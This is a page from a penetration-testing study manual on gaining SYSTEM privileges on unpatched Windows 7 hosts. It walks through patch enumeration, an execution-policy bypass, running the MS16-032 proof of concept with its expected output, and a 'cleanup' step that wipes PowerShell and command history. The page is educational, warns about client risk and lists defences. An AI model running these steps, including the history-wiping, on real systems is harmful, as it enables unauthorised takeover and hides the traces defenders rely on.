# 12 — Legacy Windows Desktop (Windows 7)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Encountering Windows 7 (EOL January 14, 2020) during an internal assessment.
>
> **FLOW:** ENUMERATE PATCHES (`systeminfo`) → ANALYZE WITH SUGGESTER → VERIFY ARCHITECTURE → EXPLOIT LOCAL PE (e.g., MS16-032) → SYSTEM
>
> **PRIMARY CHECKS:** `systeminfo`, `windows-exploit-suggester.py`, `Sherlock.ps1`, `Invoke-MS16-032.ps1`
>
> **GOAL:** Safely exploit unpatched local privilege escalation vulnerabilities on legacy desktop systems while understanding the business context (e.g., POS systems, medical devices) to provide actionable remediation.

---

## 🎯 OBJECTIVE

Identify and exploit unpatched Windows 7 systems. These systems lack modern security mitigations (Credential Guard, Device Guard, robust AppLocker, Windows Defender ATP) and are frequently vulnerable to well-known, easily exploitable local privilege escalation flaws. 

> [!WARNING]  
> Legacy desktop systems in retail (POS), healthcare, or manufacturing are often **mission-critical**. Avoid untested kernel exploits that may cause a Blue Screen of Death (BSOD). Always discuss business context with the client before active exploitation.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Windows-Exploit-Suggester (Attack Machine)
# 1. Save systeminfo output from target to a file (systeminfo.txt)
# 2. Update the local Microsoft vulnerability database
python2 windows-exploit-suggester.py --update

# 3. Run against the database
python2 windows-exploit-suggester.py --database 2021-05-13-mssb.xls --systeminfo systeminfo.txt
```

```powershell
# Sherlock.ps1 (Target Machine - Automated local vulnerability suggester)
Set-ExecutionPolicy Bypass -Scope Process
Import-Module .\Sherlock.ps1
Find-AllVulns
```

## Manual

### Patch Level & Architecture Enumeration

```cmd
# Get detailed OS version and architecture
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

# Check installed hotfixes via WMI
wmic qfe
```

> [!CHECK]  
> **Look for:**
> - Missing patches for MS16-032, MS16-135, MS16-075.
> - Architecture: Check if the OS is `x64-based PC` or `x86-based PC`. This dictates payload and exploit selection.

---

# 🧭 02 — DECISION TREE

```text
                     LEGACY WINDOWS 7 IDENTIFIED
                          │
                          ▼
                 Enumerate Patches (systeminfo / Suggester)
                          │
                          ▼
                 Vulnerable to Local PE?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Obtain Stable   Focus on Weak ACLs /
              Shell           Misconfigurations
                    │
                    ▼
              Is OS x64?
                    │           │
                   YES          NO (x86)
                    │           │
                    ▼           ▼
              Ensure Payload  Run Exploit Directly
              matches Arch
                    │
                    ▼
              Execute Local Exploit
              (e.g., MS16-032 PowerShell PoC)
                    │
                    ▼
              Verify SYSTEM Access
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — MS16-032 Secondary Logon Handle (PowerShell)

> [!WHEN]  
> `windows-exploit-suggester` or `Sherlock` indicates the system is vulnerable to MS16-032 (CVE-2016-0099), and you have a shell with the ability to execute PowerShell.

### CHECK
Verify the target architecture. If it is x64, ensure you are using an x64 PowerShell process or payload.

### EXPLOIT
```powershell
# 1. Bypass execution policy for the current process
Set-ExecutionPolicy Bypass -Scope Process

# 2. Import the MS16-032 PowerShell PoC (e.g., by FuzzySecurity / b33f)
Import-Module .\Invoke-MS16-032.ps1

# 3. Execute the exploit
Invoke-MS16-032

# Expected Output:
# [?] Operating system core count: 6
# [>] Duplicating CreateProcessWithLogonW handle
# [*] Sniffing out privileged impersonation token..
# [!] Holy handle leak Batman, we have a SYSTEM shell!!
```

### HOW IT WORKS
The exploit abuses a flaw in the Secondary Logon Service (`seclogon.dll`). It duplicates a handle, wipes the current impersonation token, builds a SYSTEM token, and races to spawn a new process with the elevated token.

---

## Attack Vector 2 — Alternative Legacy Local Exploits

> [!WHEN]  
> MS16-032 is patched, blocked by AV, or fails.

### EXPLOIT
Based on `windows-exploit-suggester` output, other common viable targets for Windows 7 SP1 include:
- **MS16-135** (`win32k.sys`): `https://www.exploit-db.com/exploits/41015/`
- **MS16-075** (Hot Potato / RottenPotato): Token manipulation via WebDAV NTLM reflection.
- **MS14-058** (`win32k.sys` TrackPopupMenu): Kernel pool overflow.

> [!WARNING]  
> Kernel exploits (like MS16-135 or MS14-058) carry a **high risk of crashing the system (BSOD)**. Use them only if safer user-mode exploits (like MS16-032) are unavailable, and ideally after discussing risk with the client.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify system context
whoami
# Expected: nt authority\system

# Verify architecture
wmic os get OSArchitecture
```

> [!SUCCESS]  
> You have successfully escalated to `SYSTEM` on the legacy desktop host.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving exploit scripts on legacy systems is a forensic artifact and a security risk.

### Action
```powershell
# Remove the PowerShell exploit script
Remove-Item .\Invoke-MS16-032.ps1

# Clear PowerShell command history
Remove-Item (Get-PSReadlineOption).HistorySavePath

# Clear command prompt history
doskey /reinstall
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LEGACY WINDOWS 7 ESCALATION
│
├── Enumerate Patches (systeminfo → windows-exploit-suggester)
├── Identify Vulnerability (e.g., MS16-032)
├── Obtain Shell (Meterpreter / PowerShell)
├── Verify Architecture (x64 vs x86)
├── Execute Local Exploit (Invoke-MS16-032)
└── Verify SYSTEM → Cleanup Scripts
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Tool |
|---|---|
| OS Info & Arch | `systeminfo \| findstr /B /C:"OS Name" /C:"System Type"` |
| Check Patches | `wmic qfe` |
| Auto-Suggest (Kali) | `python2 windows-exploit-suggester.py --database <db> --systeminfo <file>` |
| Auto-Suggest (Win) | `Import-Module .\Sherlock.ps1; Find-AllVulns` |
| Bypass PS Policy | `Set-ExecutionPolicy Bypass -Scope Process` |
| Exploit MS16-032 | `Invoke-MS16-032` |
| Verify Access | `whoami` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Patch Evasion | Vulnerability scanners flagging missing KBs | Apply patches; if impossible, implement strict network segmentation |
| PowerShell Exploits | Event ID 4104 (Script Block Logging) | Enable Script Block Logging; Constrained Language Mode (CLM) |
| Kernel Exploits | System crashes (BSOD); PatchGuard alerts | Deploy modern EDR; restrict execution of unknown binaries |
| Legacy OS Risk | Asset management audits | Decommission EOL systems; purchase Extended Security Updates (ESU) if absolutely necessary |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Context is king in legacy assessments.** Finding a Windows 7 machine is not just a "patch it" finding. A large retail client may have hundreds of Windows 7 Embedded POS systems that cannot be upgraded overnight. Your value as a penetration tester is not just finding the flaw, but helping the client understand the *business risk* and proposing realistic mitigating controls (like network segmentation or application whitelisting) until a permanent fix is viable.

> [!TLDR]  
> **1. Enumerate Patches → 2. Filter for Stable Exploits → 3. Verify Architecture → 4. Execute (MS16-032) → 5. Verify SYSTEM → 6. Cleanup & Contextualize Findings.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

